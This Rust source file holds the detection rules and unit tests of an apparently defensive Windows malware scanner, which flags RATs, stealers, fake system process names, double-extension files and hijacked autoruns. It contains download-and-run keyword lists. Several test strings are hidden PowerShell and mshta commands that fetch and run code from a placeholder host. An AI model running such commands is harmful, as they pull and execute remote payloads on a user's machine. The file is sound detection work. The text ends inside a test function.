//! Tespit kuralları. Saf fonksiyonlardır: `Snapshot` girer, `Finding` çıkar.
//!
//! Tek başına masum olabilecek işaretler (imzasız olmak, internete bağlanmak) düşük
//! puanlıdır ve ancak bir araya gelince eşiği aşar. Masum açıklaması neredeyse
//! olmayanlar (sahte svchost.exe, fatura.pdf.exe) tek başına yeter.

use crate::cmdline::{base_name, decode_powershell, extension, is_host, payload, split, with_exe};
use crate::model::*;
use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::net::IpAddr;

pub const SUSPICIOUS: u32 = 40;
pub const DANGER: u32 = 70;

/// Gerçeği yalnızca Windows klasöründe bulunan adlar.
const SYSTEM_NAMES: &[&str] = &[
    "svchost.exe",
    "lsass.exe",
    "csrss.exe",
    "winlogon.exe",
    "services.exe",
    "smss.exe",
    "wininit.exe",
    "explorer.exe",
    "spoolsv.exe",
    "taskhostw.exe",
    "dwm.exe",
    "rundll32.exe",
    "dllhost.exe",
    "runtimebroker.exe",
    "sihost.exe",
    "ctfmon.exe",
    "fontdrvhost.exe",
    "searchindexer.exe",
    "wmiprvse.exe",
    "regsvr32.exe",
];

/// Benzer yazımı (svhost, scvhost, svch0st) aranan adlar. `services` bilerek yok:
/// `service.exe` sıradan bir addır.
const IMITATED: &[&str] = &["svchost", "lsass", "csrss", "winlogon", "explorer", "spoolsv", "taskhostw", "rundll32"];

const DOCUMENT_EXTENSIONS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "jpg", "jpeg", "png", "gif", "mp4", "mp3", "zip", "rar",
];
const EXECUTABLE_EXTENSIONS: &[&str] =
    &["exe", "scr", "com", "pif", "bat", "cmd", "vbs", "vbe", "js", "jse", "wsf", "hta", "lnk", "ps1"];
const SCRIPT_EXTENSIONS: &[&str] = &["vbs", "vbe", "js", "jse", "wsf", "hta", "bat", "cmd", "ps1", "jar", "py", "pyw"];

/// Normalde internete çıkmayan, içi boşaltılıp RAT barındırmakta kullanılan Windows araçları.
const HOLLOW_TARGETS: &[&str] = &[
    "regasm.exe",
    "regsvcs.exe",
    "installutil.exe",
    "addinprocess.exe",
    "addinprocess32.exe",
    "applaunch.exe",
    "aspnet_compiler.exe",
    "caspol.exe",
    "vbc.exe",
    "jsc.exe",
    "cvtres.exe",
    "ilasm.exe",
    "notepad.exe",
    "mspaint.exe",
    "calc.exe",
    "charmap.exe",
];

/// Başkasının kodunu çalıştıran, kendisi imzalı olan diğer programlar.
const RUNNERS: &[&str] = &["node.exe", "bun.exe", "deno.exe", "electron.exe", "autohotkey64.exe", "autohotkey32.exe"];

const OFFICE: &[&str] = &["winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "onenote.exe", "mspub.exe"];
const SHELLS: &[&str] = &["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe"];

/// Yaygın RAT'ların varsayılan bağlantı noktaları.
const RAT_PORTS: &[u16] = &[1604, 2404, 4444, 4782, 5552, 6606, 7707, 8808, 8848, 54984];

const REMOTE_TOOLS: &[(&str, &str)] = &[
    ("anydesk", "AnyDesk"),
    ("teamviewer", "TeamViewer"),
    ("rustdesk", "RustDesk"),
    ("hoptodesk", "HopToDesk"),
    ("ultraviewer", "UltraViewer"),
    ("screenconnect.", "ScreenConnect"),
    ("supremo", "Supremo"),
    ("aa_v3", "Ammyy Admin"),
    ("ateraagent", "Atera"),
    ("srserver", "Splashtop"),
    ("rutserv", "Remote Utilities"),
    ("client32", "NetSupport"),
    ("rserver3", "Radmin"),
    ("winvnc", "VNC"),
    ("tvnserver", "TightVNC"),
    ("vncserver", "RealVNC"),
    ("remoting_host", "Chrome Remote Desktop"),
    ("logmein", "LogMeIn"),
    ("meshagent", "MeshCentral"),
    ("quickassist", "Windows Quick Assist"),
];

pub fn weight(r: &Reason) -> u32 {
    match r {
        Reason::ReversedName => 90,
        Reason::Masquerade { .. } | Reason::RemoteScriptAutorun => 80,
        Reason::HollowedTool | Reason::WinlogonHijack => 75,
        Reason::DoubleExtension
        | Reason::HiddenScriptAutorun
        | Reason::OfficeSpawnedShell { .. }
        | Reason::NetSupportOutsideProgramFiles => 70,
        Reason::Lookalike { .. } | Reason::ScriptHostOnline => 60,
        Reason::TamperedSignature => 50,
        Reason::DownloadAndRun => 45,
        Reason::UsesDevice { .. } => 40,
        Reason::StartsWithWindows | Reason::HiddenFile => 25,
        Reason::ScriptAutorun => 20,
        Reason::TalksToInternet { .. } | Reason::RunsFromTemp | Reason::KnownRatPort { .. } => 15,
        Reason::UnsignedInUserFolder | Reason::NewFile { .. } | Reason::PersistentConnection => 10,
        Reason::KnownStealer { .. } => 90,
        Reason::DiscordInjected => 75,
        Reason::StealsDiscordToken => 50,
        Reason::StealsBrowserPasswords => 45,
        Reason::StealsGameAccount | Reason::StealsWallets => 40,
        Reason::SendsDataTo { .. } => 30,
        Reason::HidesItsText => 25,
        Reason::StealsChatApps => 20,
        Reason::ReadsGameSession => 15,
        Reason::TakesScreenshots => 5,
        // İki ayrı programın verisini arayan artık rastlantıyla açıklanamaz.
        Reason::TookBait { places, .. } => {
            if *places > 1 {
                80
            } else {
                50
            }
        }
        Reason::OpenedSecrets { apps } => {
            if apps.len() > 1 {
                80
            } else {
                50
            }
        }
        Reason::RemoteTool { .. } | Reason::InUseBy { .. } | Reason::MaybeAMod => 0,
    }
}

pub fn is_public(ip: &IpAddr) -> bool {
    match ip {
        IpAddr::V4(v) => {
            let o = v.octets();
            !(v.is_private()
                || v.is_loopback()
                || v.is_link_local()
                || v.is_unspecified()
                || v.is_multicast()
                || v.is_broadcast()
                || (o[0] == 100 && (64..128).contains(&o[1])))
        }
        IpAddr::V6(v) => match v.to_ipv4_mapped() {
            Some(v4) => is_public(&IpAddr::V4(v4)),
            None => {
                let s = v.segments()[0];
                !(v.is_loopback()
                    || v.is_unspecified()
                    || v.is_multicast()
                    || s & 0xfe00 == 0xfc00
                    || s & 0xffc0 == 0xfe80)
            }
        },
    }
}

/// Yönetici izni olmadan yazılabilen, zararlıların yerleştiği klasörler. `p` küçük harfli olmalı.
pub fn in_user_folder(p: &str) -> bool {
    let Some(rest) = p.get(2..) else { return false };
    rest.starts_with(r"\users\")
        || rest.starts_with(r"\programdata\")
        || rest.starts_with(r"\$recycle.bin\")
        || rest.starts_with(r"\perflogs\")
        || in_temp(p)
}

fn in_temp(p: &str) -> bool {
    p.contains(r"\appdata\local\temp\") || p.contains(r"\windows\temp\")
}

fn in_program_files(p: &str) -> bool {
    p.get(2..).is_some_and(|r| r.starts_with(r"\program files\") || r.starts_with(r"\program files (x86)\"))
}

fn is_microsoft(s: &Signature) -> bool {
    matches!(s, Signature::Trusted { publisher } if publisher.starts_with("Microsoft"))
}

fn double_extension(name: &str) -> bool {
    let Some((stem, ext)) = name.rsplit_once('.') else { return false };
    let inner = stem.trim_end().rsplit_once('.').map(|(_, e)| e).unwrap_or("");
    EXECUTABLE_EXTENSIONS.contains(&ext) && DOCUMENT_EXTENSIONS.contains(&inner)
}

/// Bir harf eksik, fazla, farklı ya da komşusuyla yer değiştirmiş mi?
fn one_edit(a: &str, b: &str) -> bool {
    let (a, b): (Vec<char>, Vec<char>) = (a.chars().collect(), b.chars().collect());
    let (s, l) = if a.len() <= b.len() { (&a, &b) } else { (&b, &a) };
    match l.len() - s.len() {
        0 => {
            let d: Vec<usize> = (0..s.len()).filter(|&i| s[i] != l[i]).collect();
            d.len() == 1 || d.len() == 2 && d[1] == d[0] + 1 && s[d[0]] == l[d[1]] && s[d[1]] == l[d[0]]
        }
        1 => (0..l.len()).any(|i| l[..i] == s[..i] && l[i + 1..] == s[i..]),
        _ => false,
    }
}

fn lookalike(name: &str) -> Option<&'static str> {
    let stem = name.strip_suffix(".exe")?;
    IMITATED.iter().copied().find(|t| *t != stem && one_edit(stem, t))
}

#[derive(Default)]
struct Subject {
    name: String,
    file: Option<String>,
    procs: Vec<ProcRef>,
    autoruns: Vec<Autorun>,
    reasons: Vec<Reason>,
}

impl Subject {
    fn add(&mut self, r: Reason) {
        if !self.reasons.iter().any(|x| std::mem::discriminant(x) == std::mem::discriminant(&r)) {
            self.reasons.push(r);
        }
    }
}

/// İndirip çalıştırma kalıbı: hem ağdan alma hem de belleğe yükleyip çalıştırma.
fn downloads_and_runs(text: &str) -> bool {
    let t = text.to_ascii_lowercase();
    let fetch =
        ["downloadstring", "downloaddata", "downloadfile", "invoke-webrequest", "invoke-restmethod", "iwr ", "irm "];
    let run = ["iex", "invoke-expression", "[reflection.assembly]", "start-process", "frombase64string"];
    fetch.iter().any(|k| t.contains(k)) && run.iter().any(|k| t.contains(k))
}

fn hidden_window(args: &[String]) -> bool {
    args.windows(2).any(|w| {
        let f = w[0].to_ascii_lowercase();
        f.len() > 1
            && (f == "-w" || f.starts_with("-win"))
            && matches!(w[1].to_ascii_lowercase().as_str(), "hidden" | "h" | "1")
    })
}

/// Sürecin asıl çalıştırdığı dosya; `wscript.exe a.vbs` için `a.vbs`.
pub fn target_of(p: &Proc, exists: &dyn Fn(&str) -> bool) -> Option<String> {
    let args = p.cmdline.as_deref().map(|c| split(c, exists).1).unwrap_or_default();
    Some(payload(p.path.as_ref()?, &args))
}

/// Java, Python veya PowerShell gibi başkasının kodunu çalıştıran bir program mı?
pub fn runs_others_code(path: &str) -> bool {
    let name = base_name(path).to_lowercase();
    is_host(&name) || RUNNERS.contains(&name.as_str())
}

/// Tuzağı açanın bulgu anahtarı ve suçlanan dosyası. Java veya PowerShell gibi başkasının
/// kodunu çalıştıran programlarda suç dosyada değil, o süreçtedir.
pub fn touch_subject(p: &Proc, exists: &dyn Fn(&str) -> bool) -> Option<(String, String, bool)> {
    let target = target_of(p, exists)?;
    let lower = target.to_lowercase();
    let host = runs_others_code(&lower);
    Some((if host { format!("{lower}#{}", p.pid) } else { lower }, target, host))
}

/// İmzası ve özellikleri okunması gereken dosyalar (Windows'un kendi dosyaları hariç).
pub fn files_to_inspect(snap: &Snapshot, exists: &dyn Fn(&str) -> bool) -> BTreeMap<String, String> {
    let windows = format!(r"{}\", snap.windows_dir);
    let procs = snap.procs.iter().filter_map(|p| target_of(p, exists));
    let autoruns = snap.autoruns.iter().map(|a| {
        let (program, args) = split(&a.command, exists);
        payload(&program, &args)
    });
    procs
        .chain(autoruns)
        .chain(snap.contents.keys().cloned())
        .chain(snap.touches.iter().filter_map(|t| target_of(&t.proc, exists)))
        .map(|p| (p.to_lowercase(), p))
        .filter(|(l, _)| l.contains('\\') && (!l.starts_with(&windows) || in_temp(l)))
        .collect()
}

pub fn evaluate(snap: &Snapshot, exists: &dyn Fn(&str) -> bool) -> Vec<Finding> {
    let mut subjects: BTreeMap<String, Subject> = BTreeMap::new();
    let by_pid: HashMap<u32, &Proc> = snap.procs.iter().map(|p| (p.pid, p)).collect();
    let mut conns: HashMap<u32, Vec<&Conn>> = HashMap::new();
    for c in snap.conns.iter().filter(|c| is_public(&c.remote)) {
        conns.entry(c.pid).or_default().push(c);
    }
    let windows = format!(r"{}\", snap.windows_dir);
    let system_file = |p: &str| p.starts_with(&windows) && !in_temp(p);

    for p in &snap.procs {
        let Some(path) = &p.path else { continue };
        let lower = path.to_lowercase();
        let name = base_name(&lower).to_string();
        let args = p.cmdline.as_deref().map(|c| split(c, exists).1).unwrap_or_default();
        let target = payload(path, &args);
        let target_lower = target.to_lowercase();
        // Windows aracı bir dosya çalıştırmıyorsa bulgu o sürece aittir, dosyaya değil.
        let system = system_file(&target_lower);
        let key = if system { format!("{target_lower}#{}", p.pid) } else { target_lower.clone() };
        let s = subjects.entry(key).or_default();
        s.name = base_name(&target).to_string();
        s.file = (!system).then(|| target.clone());
        s.procs.push(ProcRef { pid: p.pid, started: p.started, name: p.name.clone() });

        let online = conns.get(&p.pid);
        if let Some(c) = online.and_then(|c| c.iter().find(|c| c.established).or(c.first())) {
            s.add(Reason::TalksToInternet { remote: format!("{}:{}", c.remote, c.port) });
            if system_file(&lower) && HOLLOW_TARGETS.contains(&name.as_str()) {
                s.add(Reason::HollowedTool);
            }
            if matches!(name.as_str(), "wscript.exe" | "cscript.exe" | "mshta.exe") {
                s.add(Reason::ScriptHostOnline);
            }
        }
        if let Some(c) = online.and_then(|c| c.iter().find(|c| RAT_PORTS.contains(&c.port))) {
            s.add(Reason::KnownRatPort { port: c.port });
        }
        if snap.persistent_pids.contains(&p.pid) && online.is_some() {
            s.add(Reason::PersistentConnection);
        }
        if SHELLS.contains(&name.as_str()) {
            if let Some(parent) = by_pid.get(&p.ppid).filter(|q| q.started <= p.started)
                && OFFICE.contains(&parent.name.to_lowercase().as_str())
            {
                s.add(Reason::OfficeSpawnedShell { parent: parent.name.clone() });
            }
            let script = format!("{} {}", args.join(" "), decode_powershell(&args).unwrap_or_default());
            if matches!(name.as_str(), "powershell.exe" | "pwsh.exe")
                && hidden_window(&args)
                && downloads_and_runs(&script)
            {
                s.add(Reason::DownloadAndRun);
            }
        }
        for c in snap.captures.iter().filter(|c| c.path.eq_ignore_ascii_case(path)) {
            s.add(Reason::UsesDevice { device: c.device });
        }
        if let Some((_, product)) = REMOTE_TOOLS.iter().find(|(n, _)| name.starts_with(n)) {
            s.add(Reason::RemoteTool {
                product: product.to_string(),
                connected: online.is_some_and(|c| c.iter().any(|c| c.established)),
            });
            if *product == "NetSupport" && in_user_folder(&lower) {
                s.add(Reason::NetSupportOutsideProgramFiles);
            }
        }
    }

    for a in &snap.autoruns {
        let (program, args) = split(&a.command, exists);
        if program.is_empty() {
            continue;
        }
        let target = payload(&program, &args);
        let lower = target.to_lowercase();
        let host = with_exe(base_name(&program)).to_lowercase();
        let bare = !lower.contains('\\');
        let system = system_file(&lower) || bare;
        let key = if system { format!("autorun#{:?}", a.kind) } else { lower.clone() };
        let s = subjects.entry(key).or_default();
        if s.name.is_empty() {
            s.name = if system { a.label.clone() } else { base_name(&target).to_string() };
            s.file = (!system).then(|| target.clone());
        }
        s.autoruns.push(a.clone());

        let whole = a.command.to_ascii_lowercase();
        let remote = ["http://", "https://", "javascript:", "vbscript:"].iter().any(|k| whole.contains(k));
        if matches!(host.as_str(), "powershell.exe" | "pwsh.exe" | "cmd.exe") {
            let decoded = decode_powershell(&args);
            if decoded.is_some() || downloads_and_runs(&whole) {
                s.add(Reason::HiddenScriptAutorun);
            }
        }
        if remote && matches!(host.as_str(), "mshta.exe" | "regsvr32.exe" | "rundll32.exe" | "wscript.exe") {
            s.add(Reason::RemoteScriptAutorun);
        }
        if matches!(a.kind, AutorunKind::Winlogon { .. }) {
            s.add(Reason::WinlogonHijack);
        }
        if in_user_folder(&lower) && SCRIPT_EXTENSIONS.contains(&extension(&lower).as_str()) {
            s.add(Reason::ScriptAutorun);
        }
        s.add(Reason::StartsWithWindows);
    }

    for (path, reasons) in &snap.contents {
        let s = subjects.entry(path.to_lowercase()).or_default();
        if s.name.is_empty() {
            s.name = base_name(path).to_string();
            s.file = Some(path.clone());
        }
        for r in reasons {
            s.add(r.clone());
        }
        for p in snap.holders.get(path).into_iter().flatten().filter_map(|pid| by_pid.get(pid)) {
            if !s.procs.iter().any(|q| q.pid == p.pid) {
                s.add(Reason::InUseBy { process: p.name.clone() });
                s.procs.push(ProcRef { pid: p.pid, started: p.started, name: p.name.clone() });
            }
        }
    }

    type Opened<'a> = (BTreeMap<&'a String, BaitKind>, BTreeSet<&'a String>);
    let mut opened: BTreeMap<String, Opened> = BTreeMap::new();
    for t in &snap.touches {
        let Some((key, target, host)) = touch_subject(&t.proc, exists) else { continue };
        let lower = target.to_lowercase();
        let signature = snap.files.get(&lower).map(|f| &f.signature);
        // Arama, yedekleme ve antivirüs programları her dosyaya bakabilir.
        if !host && (system_file(&lower) || matches!(signature, Some(Signature::Trusted { .. }))) {
            continue;
        }
        let s = subjects.entry(key.clone()).or_default();
        if s.name.is_empty() {
            s.name = base_name(&target).to_string();
            s.file = (!host).then_some(target);
        }
        let p = &t.proc;
        let alive = by_pid.get(&p.pid).is_some_and(|q| q.started == p.started);
        if alive && !s.procs.iter().any(|q| q.pid == p.pid) {
            s.procs.push(ProcRef { pid: p.pid, started: p.started, name: p.name.clone() });
        }
        if host && base_name(&lower).starts_with("java") {
            s.add(Reason::MaybeAMod);
        }
        let o = opened.entry(key).or_default();
        o.0.extend(t.baits.iter().map(|(k, v)| (k, *v)));
        o.1.extend(&t.secrets);
    }
    for (key, (places, apps)) in opened {
        let Some(s) = subjects.get_mut(&key) else { continue };
        if !places.is_empty() {
            let kinds: BTreeSet<BaitKind> = places.values().copied().collect();
            s.add(Reason::TookBait { kinds: kinds.into_iter().collect(), places: places.len() });
        }
        if !apps.is_empty() {
            s.add(Reason::OpenedSecrets { apps: apps.into_iter().cloned().collect() });
        }
    }

    let mut out: Vec<Finding> = subjects.into_iter().filter_map(|(k, s)| finish(k, s, snap)).collect();
    out.sort_by(|a, b| b.level.cmp(&a.level).then(b.score.cmp(&a.score)).then(a.key.cmp(&b.key)));
    out
}

/// Dosyaya ait işaretleri ekler, güvenilir yayıncıların masum davranışlarını eler, puanlar.
fn finish(key: String, mut s: Subject, snap: &Snapshot) -> Option<Finding> {
    if let Some(file) = s.file.clone() {
        let lower = file.to_lowercase();
        let name = base_name(&lower);
        let facts = snap.files.get(&lower).cloned().unwrap_or_default();
        let user = in_user_folder(&lower);
        let signed = matches!(facts.signature, Signature::Trusted { .. });
        let unsigned = matches!(facts.signature, Signature::Unsigned | Signature::Untrusted | Signature::Tampered);

        if SYSTEM_NAMES.contains(&name) && !is_microsoft(&facts.signature) {
            s.add(Reason::Masquerade { name: name.to_string() });
        } else if let Some(t) = lookalike(name).filter(|_| unsigned && user) {
            s.add(Reason::Lookalike { imitates: format!("{t}.exe") });
        }
        if double_extension(name) {
            s.add(Reason::DoubleExtension);
        }
        if file.contains('\u{202e}') {
            s.add(Reason::ReversedName);
        }
        if facts.signature == Signature::Tampered {
            s.add(Reason::TamperedSignature);
        }
        // Yalnızca duran bir dosyada (yeni indirilmiş bir mod gibi) bunlar olağandır.
        if unsigned && user && !(s.procs.is_empty() && s.autoruns.is_empty()) {
            s.add(Reason::UnsignedInUserFolder);
            if in_temp(&lower) {
                s.add(Reason::RunsFromTemp);
            }
            if facts.hidden {
                s.add(Reason::HiddenFile);
            }
            if let Some(days) = facts.age_days.filter(|d| *d < 7) {
                s.add(Reason::NewFile { days });
            }
        }
        // İmzalı ya da Program Files içindeki bir programın internete bağlanması,
        // Windows'la açılması veya kamera kullanması olağandır.
        if signed || !(unsigned && user) {
            s.reasons.retain(|r| {
                !matches!(
                    r,
                    Reason::TalksToInternet { .. }
                        | Reason::PersistentConnection
                        | Reason::KnownRatPort { .. }
                        | Reason::StartsWithWindows
                        | Reason::ScriptAutorun
                        | Reason::UsesDevice { .. }
                )
            });
        }
        if in_program_files(&lower) {
            s.reasons.retain(|r| !matches!(r, Reason::NetSupportOutsideProgramFiles));
        }
    } else if s.reasons.iter().all(|r| {
        matches!(
            r,
            Reason::TalksToInternet { .. }
                | Reason::PersistentConnection
                | Reason::StartsWithWindows
                | Reason::KnownRatPort { .. }
                | Reason::UsesDevice { .. }
        )
    }) {
        // Windows bileşenlerinin sıradan davranışı.
        return None;
    }

    let score = s.reasons.iter().map(weight).sum::<u32>().min(100);
    let level = if score >= DANGER {
        Level::Danger
    } else if score >= SUSPICIOUS {
        Level::Suspicious
    } else if s.reasons.iter().any(|r| matches!(r, Reason::RemoteTool { .. })) {
        Level::Notice
    } else {
        return None;
    };
    s.reasons.sort_by_key(|r| std::cmp::Reverse(weight(r)));
    let publisher = s.file.as_ref().and_then(|f| match &snap.files.get(&f.to_lowercase())?.signature {
        Signature::Trusted { publisher } => Some(publisher.clone()),
        _ => None,
    });
    Some(Finding {
        key,
        name: s.name,
        file: s.file,
        publisher,
        procs: s.procs,
        autoruns: s.autoruns,
        reasons: s.reasons,
        score,
        level,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    const APP: &str = r"C:\Users\a\AppData\Roaming\x\app.exe";

    fn snap() -> Snapshot {
        Snapshot { windows_dir: r"c:\windows".into(), ..Default::default() }
    }
    fn with_proc(mut s: Snapshot, pid: u32, path: &str, sig: Signature) -> Snapshot {
        s.procs.push(Proc {
            pid,
            name: base_name(path).into(),
            path: Some(path.into()),
            started: pid as u64,
            ..Default::default()
        });
        s.files.insert(path.to_lowercase(), FileFacts { signature: sig, hidden: false, age_days: Some(400) });
        s
    }
    fn online(mut s: Snapshot, pid: u32, port: u16) -> Snapshot {
        s.conns.push(Conn { pid, remote: "203.0.114.9".parse().unwrap(), port, established: true });
        s
    }
    fn run_key(mut s: Snapshot, cmd: &str) -> Snapshot {
        s.autoruns.push(Autorun {
            kind: AutorunKind::RunKey {
                hive: Hive::CurrentUser,
                subkey: "Run".into(),
                value: format!("v{}", s.autoruns.len()),
                wow64: false,
            },
            label: "v".into(),
            command: cmd.into(),
        });
        s
    }
    fn eval(s: &Snapshot) -> Vec<Finding> {
        evaluate(s, &|_| false)
    }
    fn trusted(p: &str) -> Signature {
        Signature::Trusted { publisher: p.into() }
    }
    fn level(s: &Snapshot) -> Option<Level> {
        eval(s).first().map(|f| f.level)
    }

    // --- Yakalanması gerekenler ---

    fn touched(mut s: Snapshot, pid: u32, places: &[(&str, BaitKind)]) -> Snapshot {
        let proc = s.procs.iter().find(|p| p.pid == pid).unwrap().clone();
        s.touches.push(Touch {
            proc,
            baits: places.iter().map(|(p, k)| (p.to_string(), *k)).collect(),
            ..Default::default()
        });
        s
    }
    const TWO: &[(&str, BaitKind)] = &[("a", BaitKind::Browser), ("b", BaitKind::Discord)];

    #[test]
    fn opening_bait_is_reported_even_after_exit() {
        let one = touched(with_proc(snap(), 7, r"D:\x\app.exe", Signature::Unsigned), 7, &TWO[..1]);
        assert_eq!(level(&one), Some(Level::Suspicious));
        let mut two = touched(with_proc(snap(), 7, r"D:\x\app.exe", Signature::Unsigned), 7, TWO);
        two.procs.clear();
        let f = eval(&two);
        assert_eq!(f[0].level, Level::Danger);
        assert!(f[0].procs.is_empty(), "kapanmış süreç durdurulmaya çalışılmamalı");
        assert_eq!(f[0].file.as_deref(), Some(r"D:\x\app.exe"));
    }

    #[test]
    fn opening_real_account_files() {
        let open = |apps: &[&str], path: &str, sig| {
            let mut s = touched(with_proc(snap(), 7, path, sig), 7, &[]);
            s.touches[0].secrets = apps.iter().map(|a| a.to_string()).collect();
            eval(&s)
        };
        let unsigned = |apps: &[&str]| open(apps, r"D:\x\app.exe", Signature::Unsigned);
        assert_eq!(unsigned(&["Chrome"])[0].level, Level::Suspicious);
        assert_eq!(unsigned(&["Chrome", "Discord"])[0].level, Level::Danger);
        assert!(
            open(&["Discord"], r"C:\Users\a\AppData\Local\Discord\Discord.exe", trusted("Discord Inc.")).is_empty()
        );
    }

    #[test]
    fn two_runs_of_one_thief_add_up() {
        let mut s = with_proc(with_proc(snap(), 7, APP, Signature::Unsigned), 8, APP, Signature::Unsigned);
        s = touched(touched(s, 7, &TWO[..1]), 8, &TWO[1..]);
        let f = eval(&s);
        assert_eq!(f.len(), 1);
        let kinds = vec![BaitKind::Browser, BaitKind::Discord];
        assert!(f[0].reasons.contains(&Reason::TookBait { kinds, places: 2 }));
    }

    #[test]
    fn bait_opened_by_a_mod_blames_the_process_not_java() {
        let java = r"C:\Program Files\Java\bin\javaw.exe";
        let f = eval(&touched(with_proc(snap(), 7, java, trusted("Oracle")), 7, TWO));
        assert_eq!(f.len(), 1);
        assert_eq!((f[0].level, &f[0].file, f[0].procs[0].pid), (Level::Danger, &None, 7));
        assert!(f[0].reasons.contains(&Reason::MaybeAMod));
        let node = r"C:\Program Files\nodejs\node.exe";
        assert_eq!(eval(&touched(with_proc(snap(), 7, node, trusted("OpenJS Foundation")), 7, TWO)).len(), 1);
        let shell = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
        let f = eval(&touched(with_proc(snap(), 7, shell, trusted("Microsoft Windows")), 7, TWO));
        assert_eq!((f.len(), f[0].procs.len(), &f[0].file), (1, 1, &None));
    }

    #[test]
    fn signed_and_windows_programs_may_look_anywhere() {
        let backup = with_proc(snap(), 7, r"C:\Program Files\Yedek\y.exe", trusted("Yedek Ltd"));
        assert!(eval(&touched(backup, 7, TWO)).is_empty());
        let mut s = with_proc(snap(), 7, r"C:\Windows\System32\SearchProtocolHost.exe", Signature::Unknown);
        s.files.clear();
        assert!(eval(&touched(s, 7, TWO)).is_empty());
    }

    #[test]
    fn fake_svchost_is_danger() {
        let s = with_proc(snap(), 1, r"C:\Users\a\AppData\Roaming\svchost.exe", Signature::Unsigned);
        assert_eq!(level(&s), Some(Level::Danger));
    }

    #[test]
    fn invoice_pdf_exe_is_danger() {
        for n in ["fatura.pdf.exe", "Fatura.PDF      .exe", "foto.jpg.scr"] {
            let s = with_proc(snap(), 1, &format!(r"C:\Users\a\Downloads\{n}"), Signature::Unsigned);
            assert_eq!(level(&s), Some(Level::Danger), "{n}");
        }
    }

    #[test]
    fn right_to_left_trick_is_danger() {
        let s = with_proc(snap(), 1, "C:\\Users\\a\\Downloads\\rapor\u{202e}fdp.exe", Signature::Unsigned);
        assert_eq!(level(&s), Some(Level::Danger));
    }

    #[test]
    fn typical_rat_combination_escalates() {
        let mut s = online(with_proc(snap(), 1, APP, Signature::Unsigned), 1, 443);
        assert_eq!(level(&s), None, "imzasız + internet tek başına yetmez");
        s = run_key(s, APP);
        assert_eq!(level(&s), Some(Level::Suspicious));
        s.files.get_mut(&APP.to_lowercase()).unwrap().hidden = true;
        s.persistent_pids.insert(1);
        assert_eq!(level(&s), Some(Level::Danger));
        let f = &eval(&s)[0];
        assert_eq!((f.procs.len(), f.autoruns.len()), (1, 1), "süreç ve başlangıç kaydı tek bulguda birleşir");
    }

    #[test]
    fn hollowed_dotnet_tool_blames_process_not_file() {
        let p = r"C:\Windows\Microsoft.NET\Framework\v4.0.30319\RegAsm.exe";
        let s = online(with_proc(snap(), 1, p, trusted("Microsoft Corporation")), 1, 6606);
        let f = &eval(&s)[0];
        assert_eq!(f.level, Level::Danger);
        assert_eq!(f.file, None, "Windows dosyası asla karantinaya aday olmaz");
    }

    #[test]
    fn office_spawning_powershell() {
        let mut s =
            with_proc(snap(), 10, r"C:\Program Files\Microsoft Office\WINWORD.EXE", trusted("Microsoft Corporation"));
        s = with_proc(
            s,
            20,
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            trusted("Microsoft Windows"),
        );
        s.procs[1].ppid = 10;
        assert_eq!(level(&s), Some(Level::Danger));
        s.procs[0].started = 99; // PID yeniden kullanılmış: gerçek ebeveyn değil
        assert_eq!(level(&s), None);
    }

    #[test]
    fn malicious_autoruns() {
        for c in [
            "powershell.exe -w hidden -enc aQBlAHgA",
            r#"mshta.exe "javascript:x""#,
            "mshta https://ornek.test/a.hta",
            r#"cmd /c powershell -c "iex (irm https://ornek.test/a)""#,
        ] {
            assert_eq!(level(&run_key(snap(), c)), Some(Level::Danger), "{c}");
        }
    }

    #[test]
    fn script_in_appdata_autorun() {
        let p = r"C:\Users\a\AppData\Roaming\u.vbs";
        let mut s = run_key(snap(), &format!(r#"wscript.exe //B "{p}""#));
        s.files.insert(p.to_lowercase(), FileFacts { signature: Signature::Unsigned, ..Default::default() });
        let f = &eval(&s)[0];
        assert_eq!(f.level, Level::Suspicious);
        assert_eq!(f.file.as_deref(), Some(p));
    }

    #[test]
    fn unsigned_program_watching_camera() {
        let mut s = with_proc(snap(), 1, APP, Signature::Unsigned);
        s.captures.push(CaptureUse { path: APP.into(), device: Device::Camera });
        assert_eq!(level(&s), Some(Level::Suspicious));
    }

    #[test]
    fn netsupport_dropped_in_appdata() {
        let s = with_proc(snap(), 1, r"C:\Users\a\AppData\Roaming\z\client32.exe", trusted("NetSupport Ltd"));
        assert_eq!(level(&s), Some(Level::Danger));
        let s = with_proc(snap(), 1, r"C:\Program Files (x86)\NetSupport\client32.exe", trusted("NetSupport Ltd"));
        assert_eq!(level(&s), Some(Level::Notice));
    }

    #[test]
    fn lookalike_names() {
        for n in ["scvhost.exe", "svch0st.exe", "svhost.exe", "lsasss.exe", "explorrer.exe"] {
            let s = with_proc(snap(), 1, &format!(r"C:\Users\a\{n}"), Signature::Unsigned);
            assert_eq!(level(&s), Some(Level::Danger), "{n}");
        }
    }

    #[test]
    fn stealer_content_merges_with_running_program() {
        let mut s = online(with_proc(snap(), 1, APP, Signature::Unsigned), 1, 443);
        s.contents.insert(APP.into(), vec![Reason::StealsDiscordToken]);
        let f = eval(&s);
        assert_eq!((f.len(), f[0].level, f[0].procs.len()), (1, Level::Danger, 1));
    }

    #[test]
    fn stealer_file_is_reported_before_it_runs() {
        let mut s = snap();
        let mod_jar = r"C:\Users\a\AppData\Roaming\.minecraft\mods\hile.jar";
        s.contents.insert(mod_jar.into(), vec![Reason::ReadsGameSession, Reason::SendsDataTo { service: "x".into() }]);
        let f = &eval(&s)[0];
        assert_eq!((f.level, f.file.as_deref()), (Level::Suspicious, Some(mod_jar)));
    }

    // --- Rahat bırakılması gerekenler ---

    #[test]
    fn signed_chat_app_is_quiet() {
        let p = r"C:\Users\a\AppData\Local\Discord\app\Discord.exe";
        let mut s = run_key(online(with_proc(snap(), 1, p, trusted("Discord Inc.")), 1, 443), p);
        s.persistent_pids.insert(1);
        s.captures.push(CaptureUse { path: p.into(), device: Device::Microphone });
        assert!(eval(&s).is_empty());
    }

    #[test]
    fn real_system_processes_are_quiet() {
        let mut s = snap();
        for (i, n) in ["svchost.exe", "lsass.exe", "dllhost.exe"].iter().enumerate() {
            let pid = i as u32 + 1;
            s = online(with_proc(s, pid, &format!(r"C:\Windows\System32\{n}"), trusted("Microsoft Windows")), pid, 443);
        }
